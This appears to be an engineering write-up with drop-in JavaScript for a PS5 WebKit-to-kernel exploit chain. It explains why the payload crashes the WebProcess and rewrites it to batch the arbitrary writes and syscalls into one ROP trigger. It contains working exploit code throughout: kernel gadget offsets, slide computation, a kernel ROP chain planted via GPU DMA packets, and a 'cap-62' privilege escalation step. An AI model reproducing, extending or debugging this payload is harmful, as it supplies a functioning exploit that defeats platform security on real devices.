# finding-lean-fire — memory-lean fire_cap62 (kill the WebProcess OOM)

Static analysis only. Drop-in payload change for
`galberik-userland/document/en/ps5/src/poc/dce_cap62.js`. Do **not** touch core
(`native/*.js`) — everything below is self-contained in the payload.

## TL;DR

The OOM is driven by the **number of `native_call`s**, not by the plan size and
not by `read_memory`. Each `native_call` runs the FontFace/CSS pipeline **twice**
(one `capture_stack` trigger + one real trigger) and re-runs `arm_stage`
(`setLineDash(FAKE_PROPERTIES)` + `configure_map_face` + `pack_callback_graph` +
`target.family`). That machinery leaks/accumulates native WebKit allocations under
GC pressure — empirically the WebProcess dies after ~3 of them. `fire_cap62`
issues **31** → dies at `W1_ok`/`chain_built`.

**Fix: collapse the entire fire into ONE ROP sequence executed with a SINGLE
trigger**, by reusing the already-proven `build_call_sequence` (the exact
mechanism that runs poc_run's whole plan — 20-odd syscalls incl. 128× `thr_new` —
in one shot, after which the process survives into `poc_main`). This is a payload
helper `native_sequence(plan)` plus a `fire_cap62` rewrite that builds a
poc_run-style `st()`/`sc()` plan.

**native_call count: 31 → 1** (one `native_sequence`, memory cost ≈ a single
`native_call`), plus one cheap `read32(RFD)`. Since a single `native_call`
demonstrably survives (3 complete today), one `native_sequence` survives.

memcpy / pipe-copy were evaluated and are **inferior** here (see §5): a bulk-copy
gadget does not exist in this harness, and a pipe/`readv` copy still costs ~8
`native_call`s (= 16 triggers) which would very likely still OOM. They're kept as
a fallback only if the single-trigger return turns out to need an explicit restore
on-console.

---

## 1. Write-primitive constraints (confirmed by reading the source)

- `write64/write32/write8/write_string/write_buffer` (arena.js) all route through
  `stage_offset(addr,size)` which throws unless
  `base+HEAP_OFFSET ≤ addr && addr+size ≤ base+STAGE_SIZE`. **Stage-arena only.**
  They cannot write WBUF (`0x600500000`) / CMDW (`0x600600000`) — those are
  GPU-mapped VAs in the WebProcess, outside the stage DataView.
- `read_memory` (boot.js) is the UAF read; **read-only**.
- The ONLY arbitrary-address write is `native_call(targets.store_rax,[addr],_,val)`
  = `mov [rdi],rax; ret`, **one qword per call**. (`W()` in current fire.)

So the 18 WBUF/CMDW qwords today cost 18 `native_call`s. That's the core problem.

## 2. Is there a bulk-copy gadget? NO

`native_context.targets` (resolve_kernel, boot.js:228-246) exposes exactly:
`syscall_wrapper, notify_fn, errno_fn, libc_strerror, capture_target, ret, ap,
pivot_target, pop_rax, pop_rdi, pop_rsi, pop_rdx, pop_rcx, pop_r8, pop_r9,
store_rax, pop_rsp`. No memcpy/bcopy/memmove/`rep movsq`.

The impl offset table (`firmware/offsets/14.00.js`) has **no RVA** for a copy
routine — only `wk_store_rax_ret = 0x385af` (`mov [rdi],rax; ret`). A grep of the
whole tree for `memcpy|bcopy|memmove|movsq` finds only comments in archived pocs.
There is no symbolic libc resolver either (only errno/strerror GOT reads to derive
`libkernel_base`). **Deriving memcpy from the module base would require an offset
we don't have and a scan we can't afford.** Option 1 (memcpy gadget) is out.

## 3. Why `native_call` OOMs but `read_memory` doesn't

`poc_main`'s scan loop issues **thousands** of `read32` → `read_memory` and
completes (it produces the beacons and reaches fire). So `read_memory` is cheap
enough. The expensive path is `native_call` specifically:

```
native_call:
  snapshot_carrier
  arm_stage()                 # setLineDash(FAKE_PROPERTIES)+configure_map_face+pack_callback_graph+target.family
  capture_stack(): trigger()  # TRIGGER #1 (font pipeline) + a read_memory
  restore_carrier
  arm_stage()                 # again
  build_call_chain(1 call)
  trigger()                   # TRIGGER #2 (font pipeline)
  finally: disarm/restore/setLineDash(DASH)
```

Two font-pipeline triggers + two `arm_stage` per call. The accumulation is
**per-call and independent of how many syscalls/writes the chain encodes.** Hence
batching N operations into ONE trigger costs the same as a single `native_call`.

## 4. The fix: single-trigger batched sequence (`native_sequence`)

`build_call_sequence(stage, targets, calls, c1, results)` (rop.js:24) compiles an
**array** of `{rax,address,args,...}` descriptors — supporting `st()` arbitrary
writes, inline immediate args, and `forward`/`store_abs` fd-plumbing — into ONE
ROP chain, pivoted and fired with ONE trigger. This is exactly how poc_run's plan
runs in the boot pass (boot.js:380-394): the whole plan, incl. the 18 `st()`
writes it already does to CMD/FILL and 128× `thr_new`, executes in a single
trigger and **the process survives** into `poc_main`. That is the proof that a
capture-derived `c1` + `build_call_sequence` returns cleanly with **no explicit
return-slot restore** (the chain pivots to `ROP_H`, never writes `*(c1)`, then
`pop_rsp c1; ret` resumes the original frame).

`native_sequence` replicates `native_call`'s scaffolding once, but calls
`build_call_sequence` (N calls) instead of `build_call_chain` (1 call). All symbols
it needs are module-global and reachable from the payload (verified):
`snapshot_carrier/restore_carrier/carrier_matches` (arw.js), `arm_stage/
trigger_stage` (call.js), `disarm_stage` (boot.js), `build_call_sequence/
seed_result` (rop.js), `is_code` (call.js), `read_qword/read_memory/stage_write64`,
`STAGE_K/CAPTURE_MARK/RESULT_OFF/STAGE_SIZE/DASH/native_context/stage_view`.

### native_call count

| phase                         | before (native_call) | after |
|-------------------------------|----------------------|-------|
| WBUF writes (pivot+C+16 chain)| 18                   | 0 (st in plan) |
| CMDW packet writes (A+B)      | 8                    | 0 (st in plan) |
| open /dev/gc                  | 1                    | 0 (sc in plan, forwarded) |
| ioctl submit A, B             | 2                    | 0 (sc in plan) |
| write(wake) + nanosleep       | 2                    | 0 (sc in plan) |
| **native_sequence (1 trigger)** | —                  | **1** |
| read32(RFD) for wfd (cheap)   | (was inside)         | 1 cheap read |
| **TOTAL heavy triggers**      | **~31 (→ OOM at ~3)**| **1** |

One `native_sequence` = 1 capture trigger + 1 real trigger ≈ the memory cost of a
single `native_call`, regardless of the ~26-entry plan. 3 `native_call`s survive
today ⇒ 1 `native_sequence` survives.

## 5. Fallback (only if on-console the single-trigger return misbehaves)

If `build_call_sequence` from `poc_main` turns out to need a `*(c1)` restore and
the WebProcess faults on return, fall back to a **`readv` pipe copy** — still far
leaner than today but using only the vetted single-call `native_call`:

- Build the WBUF blob (`0x90`B: pivot,C_kern then the 16-qword chain contiguous)
  and the CMDW blob (`0x40`B: packet A then packet B contiguous) in a stage buffer
  with `write64` (0 native_calls). Concatenate them (`0xd0`B).
- `pipe()` → `rfd2`, `wfd2=rfd2+1` (1 call).
- `write(wfd2, stage_blob, 0xd0)` (1 call).
- Build `iov=[{WBUF,0x90},{CMDW,0x40}]` in stage; `readv(rfd2, iov, 2)` scatters
  both regions in **one** syscall (1 call). WBUF/CMDW are CPU-writable
  (`PROT_RW`), so `readv` into them works.
- `open(/dev/gc)` (1), `ioctl` A (1), `ioctl` B (1), `write(wfd,wake)` (1),
  `nanosleep` (1).

**8 native_call total** (or 7 if both DMA_DATA packets are placed in one IB and
submitted with a single `ioctl` — bump the ib dword count and lay packet B right
after packet A in CMDW). Do **not** reuse the first pipe (its `rfd` is `dup2`'d to
`PIPEFD` and the parked threads `select` on it — any early write wakes them before
the chain is placed). 8 triggers may still OOM given today's ~3 ceiling, so this is
strictly a fallback. Prefer §4.

---

## 6. Drop-in code

Add `native_sequence` near the top of `dce_cap62.js` (payload scope), and replace
`fire_cap62` wholesale.

```js
// === add to dce_cap62.js (payload scope; reuses module-global core helpers) ===
// Compile an ENTIRE poc_run-style plan (st()/sc() descriptors, with forward/
// store_abs) into ONE ROP chain and fire it with a SINGLE trigger. Memory cost ~=
// one native_call regardless of plan length. Mirrors native_call's scaffolding but
// swaps build_call_chain(1 call) -> build_call_sequence(N calls). Proven survivable
// by the boot pass, which runs poc_run's whole plan this way and resumes cleanly.
function native_sequence(calls) {
  if (!native_context || !arw_handoff || !stage_view) throw new Error('native context not ready');
  if (!Array.isArray(calls) || calls.length < 1) throw new Error('empty sequence');
  for (const call of calls) {
    if (!call || !Number.isSafeInteger(call.address) || !Array.isArray(call.args)) throw new Error('SEQ_CALL');
  }
  const { stage, targets } = native_context;
  const snapshot = snapshot_carrier();
  for (let i = 0; i < calls.length; i++) seed_result(RESULT_OFF + i * 8);
  try {
    // --- capture pass: obtain the pivot rsp c1 (same as native_call's capture_stack)
    arm_stage();
    stage_write64(stage_view, CAPTURE_MARK, 0xffffffffffffffffn);
    stage_write64(stage_view, STAGE_K + 8, stage.backing + CAPTURE_MARK);
    stage_write64(stage_view, STAGE_K + 16, targets.capture_target);
    trigger_stage();
    const lo = stage_view.getUint32(CAPTURE_MARK, true);
    const hi = stage_view.getUint32(CAPTURE_MARK + 4, true);
    if (lo === 0xffffffff && hi === 0xffffffff) throw new Error('SEQ_CAPTURE_NOT_EXECUTED');
    if (!hi || hi >= 0x80000000 || lo & 7) throw new Error('SEQ_CAPTURE_INVALID');
    const c1 = hi * 4294967296 + lo;
    if (c1 >= stage.backing && c1 < stage.backing + STAGE_SIZE) throw new Error('SEQ_CAPTURE_INVALID');
    restore_carrier(snapshot);
    if (!carrier_matches(snapshot)) throw new Error('SEQ_CAPTURE_CARRIER');
    const saved = read_qword(read_memory(c1, 8, 'SEQ_CAPTURE_RETURN'), 0);  // cheap read
    if (!is_code(saved)) throw new Error('SEQ_RETURN_ADDRESS');
    // --- fire the whole sequence with ONE trigger
    arm_stage();
    build_call_sequence(stage, targets, calls, c1, RESULT_OFF);
    trigger_stage();
  } finally {
    disarm_stage();
    restore_carrier(snapshot);
    try { arw_handoff.properties_context.setLineDash(DASH); } catch (ignore) {}
  }
  if (!carrier_matches(snapshot)) throw new Error('SEQ_CARRIER_RESTORE');
  const out = [];
  for (let i = 0; i < calls.length; i++) {
    const rl = stage_view.getUint32(RESULT_OFF + i * 8, true);
    const rh = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true);
    out.push((BigInt(rh) << 32n) | BigInt(rl));
  }
  return out;
}
```

```js
// === replace fire_cap62 wholesale in dce_cap62.js ===
// LIVE cap-62: build the ROP chain + the GPU-DMA write packets as a SINGLE plan and
// fire it in ONE trigger (native_sequence). Writes land via st() (store_rax) INSIDE
// the chain -> no per-qword native_call -> no OOM. q(off)=hex string of DST[off].
function fire_cap62(q) {
  const T = native_context.targets;
  const b = (o) => BigInt('0x' + q(o));

  // SANITY GATE (unchanged): S must be a kernel .text RA and the mi_switch/sleepq
  // slides must agree, else the frame is garbage and firing would panic.
  const sVal = b(0x34b8), sqVal = b(0x34e8);
  const slide = sVal - 0x80e32b24n;
  if ((sVal >> 32n) !== 0xffffffffn || (sqVal - 0x80e472c7n) !== slide) {
    beacon('FIRE', 'ABORT bad frame: S=' + sVal.toString(16) + ' sleepqRA=' + sqVal.toString(16) + ' (slide mismatch) => NOT firing'); flush_beacons();
    return;
  }
  const g = (s) => s + slide;
  const G = { pivot: g(0x8047af6bn), pop_rax: g(0x80498da9n), pop_rcx: g(0x804993ban), pop_rbx: g(0x80465641n),
              deref: g(0x8063310fn), add_rc: g(0x80b67b0dn), or_mem: g(0x80a19154n), leave: g(0x80512073n) };
  const rbx = b(0x34c0), r14 = b(0x34d0), TD = b(0x34d8), rbp = b(0x34e0);
  const S_kern = (rbp & ~0xfffn) | 0x4b8n, C_kern = S_kern - 0x400n;
  const Soff = 0x34b8n, Coff = 0x3000n | (C_kern & 0xfffn);
  beacon('FIRE', 'enter|S_kern=' + S_kern.toString(16) + '|C_kern=' + C_kern.toString(16)); flush_beacons();

  // WriteA source (WBUF+0x00): [pivot, C_kern].  WriteB source (WBUF+0x100): 16-qword scratch chain.
  const w2 = WBUF + 0x100n;
  const CH = [0n, r14, TD, S_kern + 0x28n, G.pop_rax, TD + 0x140n, G.deref, G.pop_rcx, 0x60n, G.add_rc,
              G.pop_rcx, 0x4000000000000000n, G.or_mem, G.pop_rbx, rbx, G.leave];
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());

  // cheap read (poc_main already issues thousands): pipe read fd -> wake fd = rfd+1
  const rfd = read32(Number(RFD)), wfd = rfd + 1;

  const t = T;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });   // *addr = val

  // stage scratch (0 native_calls): gc path, two ib/arg descriptors, wake buf, timespec
  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const mkib = (cmdbuf) => {
    const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
    const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd));
    return arg;
  };
  const argA = mkib(CMDW), argB = mkib(CMDW + 0x200n);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const ts = malloc(16); write64(ts, 0n); write64(ts + 8, 200000000n);   // 0.2s dwell

  const iocA = sc(SYSCALL.ioctl, [0, 0xc0108102, argA]);   // write submit A (fd via forward)
  const iocB = sc(SYSCALL.ioctl, [0, 0xc0108102, argB]);   // write submit B

  const plan = [];
  // ---- GPU-DMA write sources (land in WBUF) ----
  plan.push(st(WBUF + 0x00n, G.pivot));
  plan.push(st(WBUF + 0x08n, C_kern));
  for (let i = 0; i < CH.length; i++) plan.push(st(w2 + BigInt(i * 8), CH[i]));
  // ---- PM4 DMA_DATA packets (land in CMDW; separate buffers avoid async clobber) ----
  plan.push(st(CMDW + 0x00n, (dmah << 32n) | header)); plan.push(st(CMDW + 0x08n, WBUF));
  plan.push(st(CMDW + 0x10n, P + Soff));               plan.push(st(CMDW + 0x18n, 0x10n));   // A: WBUF -> S, 0x10
  plan.push(st(CMDW + 0x200n, (dmah << 32n) | header)); plan.push(st(CMDW + 0x208n, w2));
  plan.push(st(CMDW + 0x210n, P + Coff));               plan.push(st(CMDW + 0x218n, 0x80n));  // B: w2 -> C, 0x80
  // ---- open gc, submit both, wake, dwell (all in-chain, forwarded fd) ----
  plan.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocA, arg: 0 }, { to: iocB, arg: 0 }] }));
  plan.push(iocA);
  plan.push(iocB);
  plan.push(sc(SYSCALL.write, [wfd, wkbuf, 1]));        // wake parked threads -> corrupted one fires its ROP
  plan.push(sc(SYSCALL.nanosleep, [ts, 0]));            // let the woken ROP run before we return

  beacon('FIRE', 'armed(seq)|slide=' + slide.toString(16) + '|TD=' + TD.toString(16) + '|S_kern=' + S_kern.toString(16) + '|wfd=' + wfd + '|calls=' + plan.length); flush_beacons();
  native_sequence(plan);   // ONE trigger for everything
  beacon('FIRE', 'survived seq (' + plan.length + ' ops, 1 trigger) => chain executed (cap-62 set)'); flush_beacons();
}
```

### Notes for implementation / on-console validation
- Semantics are byte-identical to the current fire: same `st` write values/addresses,
  same two gc submits (A=`WBUF->P+Soff` 0x10, B=`w2->P+Coff` 0x80), same wake+dwell.
  Only the *delivery* changes (31 single calls → 1 batched trigger).
- First on-console run: confirm the `FIRE` beacons reach `survived seq`. If
  `native_sequence` throws `SEQ_*`, it caught a bad capture (never fired — safe).
- If (unlikely) the WebProcess faults on return from the sequence, that would mean
  `*(c1)` needs restoring; add a trailing `st(c1_slot, saved)` is not expressible
  via the plan (c1 is a kstack addr, not known pre-capture) — instead switch to the
  §5 `readv` pipe fallback. The boot-pass precedent says this won't be needed.
- `plan.length` ≈ 27 → chain ≈ 27×~18 words ≈ 0x13xx bytes, well under
  `ROP_LIMIT=0x13c00`; result slots `RESULT_OFF..+0xd8` well under `HEAP_OFFSET=0x18000`.
```
